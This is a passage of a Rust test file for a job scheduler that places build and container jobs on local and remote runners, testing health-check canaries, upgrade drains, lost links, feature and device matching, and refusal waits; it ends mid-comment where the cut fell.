use super::*;

mod artifact_copies;
mod canary_hold;
mod cross_path;
mod disk_hold;
mod disk_pins;
mod disk_policy;
mod frozen_move;
mod health_relink;
mod health_unknown;
mod jobs_end;
mod jobs_off;
mod link_health;
mod live_facts;
mod local_child;
mod local_runner;
mod log_copy;
mod machine_block;
mod mem_hold;
mod never_hold;
mod old_protocol;
mod owner_end;
mod owner_tests;
mod pin_card;
mod probe_hold;
mod pure;
mod retention;
mod sandbox_feature;
mod sizing;
mod writer;

use super::super::transport::{Channel, Channels, LinkError, Login, Transport};

fn idle() -> Channels {
    let c = || Channel::new(Box::new(tokio::io::sink()), Box::new(tokio::io::empty()));
    Channels {
        control: c(),
        bulk_in: c(),
        bulk_out: c(),
    }
}

const IMG: &str = "img@sha256:aa";

/// A queue whose job store is `DIR/jobs.db` (every table of it on the store's one connection; `_db` is the argument
/// of the calls from before the queue had one writer: always none), whose one local slot a job holds when BUSY, and
/// which has run its restart story when the store was empty. The owner holds every plain ask until the
/// restore has run, so a queue that never restored swallows them: this is the default, and a test that needs the
/// restore not to have run (it makes the restore itself, or tests the hold) names [`test_queue_unrestored`]. A queue
/// over a store that holds jobs is the test's own restart story: it is not restored here either.
fn test_queue(
    b: &saman::Blocking,
    dir: &std::path::Path,
    _db: Option<urdr::Handle>,
    busy: bool,
) -> (TestQueue, mpsc::UnboundedReceiver<LinkEvent>) {
    let fresh = !eitri::fs::present(b, dir.join("jobs.db"));
    let (q, rx) = test_queue_unrestored(b, dir, None, busy);
    if fresh {
        let alive = busy.then(|| "xbusy".to_string()).into_iter().collect();
        // no runtime: a test may call this inside its own `block_on`
        let restored = super::hand::block(q.restore_owned(Kept::default(), alive));
        assert!(restored.is_ok(), "the test queue's restore: {restored:?}");
    }
    (q, rx)
}

/// [`test_queue`] before its restart story has run: the owner holds every plain ask (only a setup is answered) until the
/// test restores it.
fn test_queue_unrestored(
    b: &saman::Blocking,
    dir: &std::path::Path,
    _db: Option<urdr::Handle>,
    busy: bool,
) -> (TestQueue, mpsc::UnboundedReceiver<LinkEvent>) {
    let (q, rx) = Queue::for_test(
        b,
        QueueCfg {
            hub_id: "h".into(),
            exec_root: dir.to_path_buf(),
            local: one_slot_runner(b, dir),
            store: dir.join("jobs.db"),
        },
    );
    if busy {
        q.adopt_on_owner("xbusy", Priority::P1, 100);
    }
    (q, rx)
}

/// This machine's runner with one slot over DIR. The helpers here are called from sync tests and from inside a test's
/// runtime alike: its open is a step on a thread of its own ([`crate::blocking`]).
fn one_slot_runner(b2: &saman::Blocking, dir: &std::path::Path) -> LocalRunner {
    let at = dir.to_path_buf();
    crate::blocking(b2, move |b| {
        LocalRunner::new(b, super::super::local::Admission::Fixed(1), &at)
    })
}

/// [`crate::runners::here::start`] as a step on a thread of its own (the test's runtime is the step's, so the
/// supervisor starts there).
fn start_here(
    b2: &saman::Blocking,
    q: &Arc<Queue>,
    spec: crate::runners::here::Spec,
) -> villa::Result<()> {
    let q = Arc::clone(q);
    crate::blocking(b2, move |b| crate::runners::here::start(b, &q, spec))
}

fn remote(name: &str, grace_s: u64) -> RemoteRunner {
    RemoteRunner {
        os: Default::default(),
        arch: "x86_64".into(),
        name: name.into(),
        trust: RunnerTrust::Mine,
        accept: Accept::All,
        grace_s,
        image: Some(IMG.into()),
    }
}

/// Runner NAME on a link that is fed by hand (what it is sent goes nowhere), its bundle proven by a check before.
fn add(q: &Arc<Queue>, name: &str, grace_s: u64) {
    prove(q, name);
    add_unproven(q, name, grace_s);
}

/// The end tick T told of job ID, as its result's text.
fn end_of(t: &Ticked, id: &str) -> Option<String> {
    t.outcomes.iter().find_map(|o| match o {
        Outcome::Done { id: i, result, .. } if i == id => Some(result.to_string()),
        _ => None,
    })
}

/// Runner NAME's bundle proven by a health check before (the store's health row), for a test that adds it itself.
fn prove(q: &Queue, name: &str) {
    let name = name.to_string();
    q.core(move |st| {
        st.store
            .set_health(&name, Some(&Health::Healthy { at: 1 }))
            .unwrap();
    });
}

/// [`add`] for a runner whose bundle no check has proven (none passed since its add or its upgrade).
fn add_unproven(q: &Arc<Queue>, name: &str, grace_s: u64) {
    q.add_runner_on_owner(
        remote(name, grace_s),
        Session::start(name, idle(), q.route(), q.link_events()),
    );
}

/// This machine's own runner (the in-process one) linked, its bundle proven and ready, with the FEATURES its probe
/// found (`podman`, `kvm`): the machine a job that is not pinned here is offered, as to any runner.
fn local_runner(q: &Arc<Queue>, features: &[&str]) {
    add(q, LOCAL, 600);
    hello(q, LOCAL, true, 100);
    ready(q, LOCAL, 8000, &[], &[], 100);
    q.set_features_on_owner(LOCAL, features.iter().map(|f| f.to_string()).collect());
}

/// Job ID, offered to runner RUNNER, ended with VERDICT at NOW as that runner's `finished` frame says.
fn finished_on(q: &Queue, runner: &str, id: &str, verdict: &str, now: u64) {
    let r = current(q, id);
    admitted(q, runner, &r, 256, now);
    started(q, runner, &r, now);
    frame(
        q,
        runner,
        Frame::Finished {
            r,
            result: json!({ "verdict": verdict }),
        },
        now,
    );
}

/// Runner RUNNER's frame F, read on its current link, at NOW.
fn frame(q: &Queue, runner: &str, f: Frame, now: u64) -> Vec<Outcome> {
    let link = link_of(q, runner);
    q.on_link(
        LinkEvent::Frame {
            runner: runner.into(),
            link,
            frame: f,
        },
        now,
    )
}

/// The number of runner RUNNER's current link (0: the queue has no runner of that name).
fn link_of(q: &Queue, runner: &str) -> u64 {
    let name = runner.to_string();
    q.core(move |st| st.runners.get(&name).map_or(0, |r| r.session.id()))
}

fn hello(q: &Queue, runner: &str, linger: bool, now: u64) {
    let f = Frame::HelloOk {
        version: PROTO_VERSION,
        bundle: String::new(),
        hub_id: "h".into(),
        runner_id: String::new(),
        boot_id: String::new(),
        linger,
        attempts: vec![],
        missing: vec![],
    };
    frame(q, runner, f, now);
}

fn ready(q: &Queue, runner: &str, free_mib: i64, slots: &[String], images: &[&str], now: u64) {
    ready_listing(q, runner, free_mib, slots, images, now, None);
}

/// [`ready`] as a truthful runner sends it: it lists the attempts it said it holds started. RUNNING: a list of the
/// test's own (a runner that lost its attempts), instead.
fn ready_listing(
    q: &Queue,
    runner: &str,
    free_mib: i64,
    slots: &[String],
    images: &[&str],
    now: u64,
    running: Option<Vec<JobRef>>,
) {
    let name = runner.to_string();
    let running = running.unwrap_or_else(|| q.core(move |st| st.attempts.held(&name)));
    let f = Frame::Ready {
        free_mib,
        mem_available_mib: 7000,
        free_cpu: 8.0,
        psi: Default::default(),
        running,
        slots: slots.to_vec(),
        images: images.iter().map(|i| i.to_string()).collect(),
        on_battery: false,
        sampled_ms: 0,
        ours_mib: 0,
        others_mib: 0,
        frozen: vec![],
    };
    frame(q, runner, f, now);
}

/// Job ID (its command `make ID`, so each job has its own history key) of priority OWN needing MEM_MIN MiB; any
/// job may leave this machine.
fn job(id: &str, own: Priority, mem_min: u64) -> Submit {
    let mut spec = blank_spec(id);
    spec.command = vec!["make".into(), id.into()];
    spec.mem_mib = Range {
        min: mem_min,
        max: mem_min.max(4096),
    };
    Submit {
        id: id.into(),
        session: Some("s1".into()),
        own,
        spec,
        place: Placement {
            send: SendMode::All,
            image: Some(IMG.into()),
            ..Placement::default()
        },
        pending: Value::Null,
        inputs: None,
    }
}

/// [`job`] of a stage: a runner job (it carries its pack), which goes to runners only, this machine's own among them,
/// and is never started in place.
fn stage_job(id: &str, own: Priority, mem_min: u64) -> Submit {
    let mut s = job(id, own, mem_min);
    s.place.pack = Some(super::super::check::PackJob {
        stage: "nextest".into(),
        ..Default::default()
    });
    s
}

/// [`job`] of a kind that acts in place (a session's, a sealed, a keyed one, a server): pinned to this machine's own
/// in-place path, offered to no runner.
fn here_job(id: &str, own: Priority, mem_min: u64) -> Submit {
    let mut s = job(id, own, mem_min);
    s.spec.local_only = true;
    s
}

fn current(q: &Queue, id: &str) -> JobRef {
    let job = id.to_string();
    q.core(move |st| {
        let (attempt, a) = st.attempts.current(&job).expect("an attempt");
        JobRef {
            job: job.clone(),
            attempt,
            nonce: a.nonce,
        }
    })
}

fn admitted(q: &Queue, runner: &str, r: &JobRef, reserve_mib: u64, now: u64) {
    let grant = forseti::Grant {
        cores: 1,
        mem_cap_mib: reserve_mib,
        reserve_mib,
    };
    frame(
        q,
        runner,
        Frame::Admit {
            r: r.clone(),
            grant,
        },
        now,
    );
}

fn started(q: &Queue, runner: &str, r: &JobRef, now: u64) {
    let f = Frame::Started {
        r: r.clone(),
        unit: "u".into(),
        at: now,
    };
    frame(q, runner, f, now);
}

fn lost(q: &Queue, runner: &str, now: u64) -> Vec<Outcome> {
    q.on_link(
        LinkEvent::Lost {
            runner: runner.into(),
            why: "test".into(),
        },
        now,
    )
}

/// The canary of runner NAME's health check now, if it has one.
fn canary_of(q: &Queue, name: &str) -> Option<String> {
    let name = name.to_string();
    q.core(move |st| st.runners[&name].check.as_ref()?.canary.clone())
}

/// Runner NAME's health check at NOW answered in full: the probe passes the contract, the clock is the hub's, the
/// canary (offered by the tick before) ends VERDICT; then a tick judges it.
fn check_answered(q: &Queue, name: &str, verdict: &str, now: u64) {
    let probe = Frame::ProbeResult {
        facts: Some(sleipnir::proto::Facts {
            disk_free_gb: 100,
            ..Default::default()
        }),
        missing: vec![],
        limits: None,
        features: vec![],
        mem_available_mib: 8192,
    };
    check_answered_with(q, name, probe, verdict, now);
}

/// [`check_answered`] with the probe's answer PROBE (a late tool, a probe with no facts).
fn check_answered_with(q: &Queue, name: &str, probe: Frame, verdict: &str, now: u64) {
    frame(q, name, probe, now);
    q.on_link(
        LinkEvent::Clock {
            runner: name.into(),
            skew: health::Skew {
                ms: 0,
                within_ms: 5,
            },
            slow: None,
            watch: None,
        },
        now,
    );
    let canary = canary_of(q, name).expect("the check's canary is offered");
    let c = current(q, &canary);
    admitted(q, name, &c, 256, now);
    started(q, name, &c, now);
    frame(
        q,
        name,
        Frame::Finished {
            r: c,
            result: json!({ "verdict": verdict }),
        },
        now,
    );
    q.tick(now);
}

// [D] pure (w5f commit 8): an added runner is unproven: no job goes there before its canary, due at its first link,
// passes; it waits saying so; after the pass the job goes, and the store keeps the runner healthy
#[test]
fn an_added_runner_gets_no_job_before_its_canary_passes() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            add_unproven(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.submit_on_owner(job("x1", Priority::P3, 64), 100);
            assert_eq!(placed(&q, 100), None, "no job before the check");
            let waiting = q.row_on_owner("x1").unwrap().waiting.unwrap_or_default();
            assert!(
                waiting.contains("r1: its runner's health check has not passed yet"),
                "{waiting}"
            );
            assert_eq!(
                q.runner_on_owner("r1").unwrap().state.text(),
                "unproven: its health check runs"
            );
            check_answered(&q, "r1", "Pass", 101);
            assert_eq!(placed(&q, 102).as_deref(), Some("r1"));
            assert_eq!(
                q.core(|st| st.store.health("r1")),
                Health::Healthy { at: 101 },
                "kept in the store"
            );
        })
    })
    .unwrap();
}

// [D] pure (w5f commit 8): an unproven runner's failed check keeps it out with the check's words, no strike; the
// store keeps it failed, and a hub restart (a new queue on the same store) keeps it unproven, its check due at once
#[test]
fn an_unproven_runner_that_fails_its_check_stays_out_across_a_restart() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            {
                let (q, _rx) = test_queue(b, dir.path(), None, true);
                add_unproven(&q, "r1", 600);
                hello(&q, "r1", true, 100);
                q.tick(100);
                check_answered(&q, "r1", "Red", 101);
                let r1 = q.runner_on_owner("r1").unwrap();
                assert_eq!(r1.strikes, 0, "{r1:?}");
                assert!(
                    r1.state
                        .text()
                        .starts_with("unproven: its health check failed: "),
                    "{r1:?}"
                );
                // the hub's end: the old queue's owner and its writer end before a new queue opens the file (one writer per
                // file)
                assert!(q.end(b).is_some(), "the old queue ended");
            }
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            add_unproven(&q, "r1", 600);
            hello(&q, "r1", true, 200);
            ready(&q, "r1", 8000, &[], &[], 200);
            q.submit_on_owner(job("x1", Priority::P3, 64), 200);
            assert_eq!(placed(&q, 200), None, "still unproven after the restart");
            assert!(canary_of(&q, "r1").is_some(), "its check is due at once");
        })
    })
    .unwrap();
}

// [D] pure (w5f commit 8): `runner upgrade` drains its runner: no new job goes there, the upgrade hears nothing while
// an attempt runs, and is told once that attempt ends
#[test]
fn an_upgrade_drain_waits_for_the_running_attempt() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.submit_on_owner(job("x1", Priority::P3, 64), 100);
            assert_eq!(placed(&q, 100).as_deref(), Some("r1"));
            let a = current(&q, "x1");
            admitted(&q, "r1", &a, 256, 101);
            started(&q, "r1", &a, 101);
            let mut told = q.upgrade_drain_on_owner("r1");
            q.submit_on_owner(job("x2", Priority::P3, 64), 102);
            q.tick(102);
            assert_eq!(
                q.row_on_owner("x2").unwrap().machine,
                None,
                "no new job while it drains"
            );
            assert!(told.try_recv().is_err(), "x1 still runs");
            frame(
                &q,
                "r1",
                Frame::Finished {
                    r: a,
                    result: json!({"verdict": "Pass"}),
                },
                103,
            );
            q.tick(104);
            assert_eq!(told.try_recv(), Ok(Ok(())), "drained");
            q.upgrade_done_on_owner("r1");
            q.tick(105);
            assert_eq!(q.row_on_owner("x2").unwrap().machine.as_deref(), Some("r1"));
        })
    })
    .unwrap();
}

// [D] pure (w5f commit 8): an upgrade's drain past its limit names the attempts still running and ends: the runner
// takes jobs again; an upgrade that stopped waiting (its answer dropped) ends its drain too
#[test]
fn an_upgrade_drain_past_its_limit_names_the_attempts_and_ends() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.submit_on_owner(job("x1", Priority::P3, 64), 100);
            assert_eq!(placed(&q, 100).as_deref(), Some("r1"));
            let a = current(&q, "x1");
            admitted(&q, "r1", &a, 256, 101);
            started(&q, "r1", &a, 101);
            let mut told = q.upgrade_drain_on_owner("r1");
            q.tick(102);
            q.tick(102 + forseti::drain::DRAIN_ABANDON_S);
            assert_eq!(
                told.try_recv(),
                Ok(Err(vec![format!("x1.{}", a.attempt)])),
                "the attempts still running"
            );
            assert_eq!(
                q.runner_on_owner("r1").unwrap().state.text(),
                "ready",
                "it takes jobs again"
            );
            drop(q.upgrade_drain_on_owner("r1"));
            q.tick(103 + forseti::drain::DRAIN_ABANDON_S);
            assert_eq!(
                q.runner_on_owner("r1").unwrap().state.text(),
                "ready",
                "a stopped upgrade ends its drain"
            );
        })
    })
    .unwrap();
}

// [D] pure (links fed by hand; the org hub, 2026-11-28 06:22): a link lost while the health check's canary runs is
// no verdict on the runner: the check is dropped, never a strike or a bench, and a fresh one starts on the new
// link, whose pass returns the runner checked with no strikes
#[test]
fn a_link_lost_during_the_check_abandons_it_and_the_next_passes() {
    saman::entry(|b2| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b2, dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.check_now_on_owner("r1");
            q.tick(100);
            let first = canary_of(&q, "r1").expect("the check's canary is offered");
            let a = current(&q, &first);
            admitted(&q, "r1", &a, 256, 101);
            started(&q, "r1", &a, 101);
            lost(&q, "r1", 105);
            // the redial: a new link a few seconds later
            hello(&q, "r1", true, 110);
            ready(&q, "r1", 8000, &[], &[], 110);
            q.tick(110);
            let second = canary_of(&q, "r1").unwrap_or_default();
            assert_ne!(second, first, "a fresh check on the new link");
            let probe = Frame::ProbeResult {
                facts: Some(sleipnir::proto::Facts {
                    disk_free_gb: 100,
                    ..Default::default()
                }),
                missing: vec![],
                limits: None,
                features: vec![],
                mem_available_mib: 8192,
            };
            frame(&q, "r1", probe, 111);
            q.on_link(
                LinkEvent::Clock {
                    runner: "r1".into(),
                    skew: health::Skew {
                        ms: 0,
                        within_ms: 5,
                    },
                    slow: None,
                    watch: None,
                },
                111,
            );
            if !second.is_empty() {
                let b = current(&q, &second);
                admitted(&q, "r1", &b, 256, 111);
                started(&q, "r1", &b, 111);
                frame(
                    &q,
                    "r1",
                    Frame::Finished {
                        r: b,
                        result: json!({"verdict": "Pass"}),
                    },
                    112,
                );
            }
            // judged by now, the old check too had it stayed (its wait is over)
            q.tick(112 + health::CHECK_WAIT_S);
            let r1 = q.runner_on_owner("r1").unwrap();
            assert_eq!((r1.strikes, r1.state.text()), (0, "ready".into()), "{r1:?}");
            assert!(
                r1.checked.is_some(),
                "the check on the new link passed: {r1:?}"
            );
        })
    })
    .unwrap();
}

// [D] pure (a link fed by hand, jobs.db in a folder): once its runner says `started`, the attempt is kept
// `running` in jobs.db, not `offered`
#[test]
fn a_started_attempt_is_kept_running_in_jobs_db() {
    saman::entry(|b2| {
    saman::block_on_current(async move {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(b2, dir.path(), None, true);
        add(&q, "r1", 600);
        hello(&q, "r1", true, 100);
        q.submit_on_owner(job("x1", Priority::P3, 64), 100);
        q.tick(100);
        let r = current(&q, "x1");
        admitted(&q, "r1", &r, 64, 101);
        started(&q, "r1", &r, 102);
        q.flush().await;
        let path = dir.path().join("jobs.db");
        let file = crate::blocking(b2, move |b| {
            urdr::open_store(
                b,
                &urdr::StoreSpec {
                    path,
                    mode: urdr::Mode::ReadOnly,
                    schema: Some(&crate::jobs_db::SCHEMA),
                },
            )
        })
        .unwrap();
        let state: String = file
            .query_row(
                "select json_extract(body, '$.state.state') from attempt where job = 'x1' and n = 1",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(state, "running");
    })
}).unwrap();
}

// [D] pure (a link fed by hand): a `hello` without linger says the runner's jobs end with its link, so a lost link
// requeues its attempt at once; a later `hello` with linger gives the registry's grace back, and the next lost
// link only detaches the attempt
#[test]
fn a_hello_without_linger_ends_its_attempts_with_the_link() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", false, 100);
            q.submit_on_owner(job("x1", Priority::P3, 64), 100);
            q.tick(100);
            let r = current(&q, "x1");
            started(&q, "r1", &r, 101);
            lost(&q, "r1", 110);
            let row = q.row_on_owner("x1").unwrap();
            assert_eq!(row.machine, None, "{row:?}");
            assert_eq!(
                row.waiting.as_deref(),
                Some("back in the queue: its runner was lost")
            );
            assert!(q.set_session_on_owner(
                "r1",
                Session::start("r1", idle(), q.route(), q.link_events())
            ));
            hello(&q, "r1", true, 120);
            q.tick(120);
            let r = current(&q, "x1");
            assert_eq!(r.attempt, 2);
            started(&q, "r1", &r, 121);
            lost(&q, "r1", 130);
            let row = q.row_on_owner("x1").unwrap();
            assert_eq!(
                (row.machine.as_deref(), row.attempt),
                (Some("r1"), Some(2)),
                "{row:?}"
            );
            let (detached, shown) = q.core(|st| {
                let a = st.attempts.attempt("x1", 2).unwrap();
                (
                    matches!(a.state, attempts::AttemptState::Detached { .. }),
                    format!("{a:?}"),
                )
            });
            assert!(detached, "{shown}");
        })
    })
    .unwrap();
}

/// A Mac runner `m1` running a job, whose last `ready` said ON_BATTERY; then its link is lost.
fn mac_goes_quiet(b: &saman::Blocking, on_battery: bool) -> (tempfile::TempDir, TestQueue) {
    let dir = tempfile::tempdir().unwrap();
    let (q, _rx) = test_queue(b, dir.path(), None, true);
    prove(&q, "m1");
    q.add_runner_on_owner(
        RemoteRunner {
            os: Os::Macos,
            image: None,
            ..remote("m1", 600)
        },
        Session::start("m1", idle(), q.route(), q.link_events()),
    );
    hello(&q, "m1", true, 100);
    let f = Frame::Ready {
        free_mib: 8192,
        mem_available_mib: 8192,
        free_cpu: 8.0,
        psi: Default::default(),
        running: vec![],
        slots: vec![],
        images: vec![],
        on_battery,
        sampled_ms: 0,
        ours_mib: 0,
        others_mib: 0,
        frozen: vec![],
    };
    frame(&q, "m1", f, 100);
    let mut s = job("x1", Priority::P3, 64);
    s.spec.os = Os::Macos;
    s.place.image = None;
    q.submit_on_owner(s, 100);
    q.tick(100);
    let r = current(&q, "x1");
    started(&q, "m1", &r, 101);
    lost(&q, "m1", 110);
    (dir, q)
}

// [D] pure: a Mac job needing a Homebrew package or a toolchain no Mac runner has waits, and its reason is the
// user's line to fix it (the runner user never installs into Homebrew) and the check that installs the toolchain
#[test]
fn a_job_needing_a_missing_package_waits_with_the_install_line() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            prove(&q, "m1");
            q.add_runner_on_owner(
                RemoteRunner {
                    os: Os::Macos,
                    image: None,
                    ..remote("m1", 600)
                },
                Session::start("m1", idle(), q.route(), q.link_events()),
            );
            hello(&q, "m1", true, 100);
            assert_eq!(q.available_mib_on_owner("m1"), None);
            ready(&q, "m1", 8192, &[], &[], 100);
            // what the runner list counts the room for jobs from
            assert_eq!(q.available_mib_on_owner("m1"), Some(7000));
            let mut s = job("x1", Priority::P3, 64);
            s.spec.os = Os::Macos;
            s.spec.features = vec!["brew:cmake@3.31".into(), "tool:rust@1.95".into()];
            s.place.image = None;
            q.submit_on_owner(s, 100);
            // only the user's install can place it (the Mac lacks the package, this machine is no Mac): it ends at once,
            // its end naming the lines to run
            let t = q.tick(100);
            assert!(q.row_on_owner("x1").is_none());
            let why = end_of(&t, "x1").unwrap_or_default();
            assert!(why.contains("brew install cmake"), "{why}");
            assert!(
                why.contains("`drgnx runner check` on the Mac installs the toolchains"),
                "{why}"
            );
        })
    })
    .unwrap();
}

/// A container job `x1` (any job may leave this machine) on a queue whose machine is free and has no podman.
fn container_job_without_local_podman(b: &saman::Blocking, dir: &std::path::Path) -> TestQueue {
    let (q, _rx) = test_queue(b, dir, None, false);
    let mut s = job("x1", Priority::P3, 64);
    s.spec.derived.container = true;
    q.submit_on_owner(s, 100);
    q
}

// [D] pure (w5f gate step 2: the real path's container stage was launched on a hub without podman and refused at its
// start): placement alone decides where a container job runs. No machine has podman (this one has none, there is no
// runner): the job ends at once, its end naming `drgnx doctor`
#[test]
fn a_container_job_no_machine_has_podman_for_ends_naming_drgnx_doctor() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let q = container_job_without_local_podman(b, dir.path());
            let t = q.tick(100);
            assert!(q.row_on_owner("x1").is_none(), "{:?}", q.row_on_owner("x1"));
            let why = end_of(&t, "x1").unwrap_or_default();
            assert!(
                why.contains("local: container jobs need podman, none here (`drgnx doctor`)"),
                "{why}"
            );
        })
    })
    .unwrap();
}

// [D] pure (w5f gate step 2): a container job on a hub without podman runs on a runner (its canary ran a container
// there), never here, though this machine is free
#[test]
fn a_container_job_on_a_hub_without_podman_runs_on_a_runner() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let q = container_job_without_local_podman(b, dir.path());
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            assert_eq!(placed(&q, 100).as_deref(), Some("r1"));
        })
    })
    .unwrap();
}

// [D] pure (w5f gate step 2: a stage's `machine = "rone"` placed it here): a job pinned to a runner waits for it while
// its runner is unproven, never runs on this free machine, and goes there once its canary passes
#[test]
fn a_job_pinned_to_an_unproven_runner_waits_for_it_and_never_runs_here() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, false);
            add_unproven(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            let mut s = job("x1", Priority::P3, 64);
            s.place.machine = Machine::Runner("r1".into());
            q.submit_on_owner(s, 100);
            assert_eq!(placed(&q, 100), None, "not here, not yet there");
            let waiting = q.row_on_owner("x1").unwrap().waiting.unwrap_or_default();
            assert!(
                waiting.contains("r1: its runner's health check has not passed yet"),
                "{waiting}"
            );
            check_answered(&q, "r1", "Pass", 101);
            assert_eq!(placed(&q, 102).as_deref(), Some("r1"));
        })
    })
    .unwrap();
}

// [D] pure: a Linux runner has the features its probe offered, not the job's: a `gpu` job is
// not placed on a runner whose probe lacks it, and is once its probe offers it
#[test]
fn a_linux_runner_has_only_its_probes_features() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let feature = "gpu";
            {
                let dir = tempfile::tempdir().unwrap();
                let (q, _rx) = test_queue(b, dir.path(), None, true);
                add(&q, "r1", 600);
                hello(&q, "r1", true, 100);
                let probe = |features: &[&str]| Frame::ProbeResult {
                    facts: None,
                    missing: vec![],
                    limits: None,
                    features: features.iter().map(|f| f.to_string()).collect(),
                    mem_available_mib: 16_384,
                };
                frame(&q, "r1", probe(&["podman"]), 100);
                let mut s = job("x1", Priority::P3, 64);
                s.spec.features = vec![feature.into()];
                q.submit_on_owner(s, 100);
                q.tick(100);
                let row = q.row_on_owner("x1").unwrap();
                assert_eq!(row.machine, None, "{feature}: {row:?}");
                frame(&q, "r1", probe(&["podman", feature]), 101);
                q.tick(101);
                let row = q.row_on_owner("x1").unwrap();
                assert_eq!(row.machine.as_deref(), Some("r1"), "{feature}: {row:?}");
            }
        })
    })
    .unwrap();
}

/// A queue with runner `r1` whose probe found PROBED, and a job `x1` of project "drgnx" that needs FEATURES; the
/// machine here is busy, so the runner is the only place the job can go.
fn feature_queue(
    b: &saman::Blocking,
    probed: &[&str],
    features: &[&str],
    project: &str,
) -> (tempfile::TempDir, TestQueue) {
    let dir = tempfile::tempdir().unwrap();
    let (q, _rx) = test_queue(b, dir.path(), None, true);
    add(&q, "r1", 600);
    hello(&q, "r1", true, 100);
    let probe = Frame::ProbeResult {
        facts: None,
        missing: vec![],
        limits: None,
        features: probed.iter().map(|f| f.to_string()).collect(),
        mem_available_mib: 16_384,
    };
    frame(&q, "r1", probe, 100);
    let mut s = job("x1", Priority::P3, 64);
    s.spec.features = features.iter().map(|f| f.to_string()).collect();
    s.spec.project = ProjectId::from(project);
    q.submit_on_owner(s, 100);
    (dir, q)
}

// [D] pure (Task 33): a job no machine can take for a missing device waits saying, per machine, what is missing
#[test]
fn a_job_waits_naming_the_missing_device_per_runner() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let (_d, q) = feature_queue(b, &["podman"], &["kvm"], "drgnx");
            q.tick(100);
            let waiting = q.row_on_owner("x1").unwrap().waiting.unwrap_or_default();
            assert!(waiting.contains("r1: no /dev/kvm"), "{waiting}");
        })
    })
    .unwrap();
}

fn enable(q: &Queue, rows: &[(Feature, &str)]) {
    q.set_enabled_on_owner(
        "r1",
        rows.iter()
            .map(|(f, p)| (*f, ProjectId::from(*p)))
            .collect(),
    );
}

fn placed(q: &Queue, now: u64) -> Option<String> {
    q.tick(now);
    q.row_on_owner("x1").unwrap().machine
}

// [D] pure: a runner that refuses an offer for the gap between starts (`Gap { secs }`) is a timed wait on that
// machine: no start is offered to it before the gap is over (one offer, not one at every tick), the job waits saying
// when the next start is, and it is offered again when the gap ends; a refusal never ends the job
#[test]
fn a_gap_refusal_holds_the_runner_until_the_gap_is_over() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.submit_on_owner(job("x1", Priority::P3, 64), 100);
            assert_eq!(placed(&q, 100).as_deref(), Some("r1"));
            let r = current(&q, "x1");
            frame(
                &q,
                "r1",
                Frame::Refuse {
                    r,
                    why: "Gap { secs: 10 }".into(),
                    reason: Some(forseti::WaitReason::Gap { secs: 10 }),
                },
                101,
            );
            for now in 101..111 {
                ready(&q, "r1", 8000, &[], &[], now);
                assert_eq!(placed(&q, now), None, "{now}: no offer inside the gap");
            }
            let why = q.row_on_owner("x1").unwrap().waiting.unwrap();
            assert!(why.contains("the next start is in"), "{why}");
            ready(&q, "r1", 8000, &[], &[], 111);
            assert_eq!(
                placed(&q, 111).as_deref(),
                Some("r1"),
                "offered again when the gap is over"
            );
        })
    })
    .unwrap();
}

// [D] pure: a job whose tree is in no registered project never goes to a runner, even one that is free while this
// machine is busy: it waits saying why; the same job of a registered project goes
#[test]
fn an_unregistered_job_waits_as_not_registered() {
    saman::entry(|b| {
    saman::block_on_current(async move {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(b, dir.path(), None, true);
        add(&q, "r1", 600);
        hello(&q, "r1", true, 100);
        let mut s = job("x1", Priority::P3, 64);
        s.place.unregistered = Some("its tree is in no registered project".into());
        q.submit_on_owner(s, 100);
        assert_eq!(placed(&q, 100), None);
        // the wait names every machine with its refusal (this one busy, the runner refusing the unregistered tree)
        assert_eq!(
            q.row_on_owner("x1").unwrap().waiting.as_deref(),
            Some(
                "local: every job slot of the machine is in use; r1: its tree is in no registered project"
            )
        );
        let mut s = job("x2", Priority::P3, 64);
        s.spec.project = ProjectId::from("p1");
        q.submit_on_owner(s, 101);
        q.tick(101);
        assert_eq!(q.row_on_owner("x2").unwrap().machine.as_deref(), Some("r1"));
    });
}).unwrap();
}

// [D] pure: an opt-in feature (`render`, with the GPU its probe found) is offered to a job of the project it was
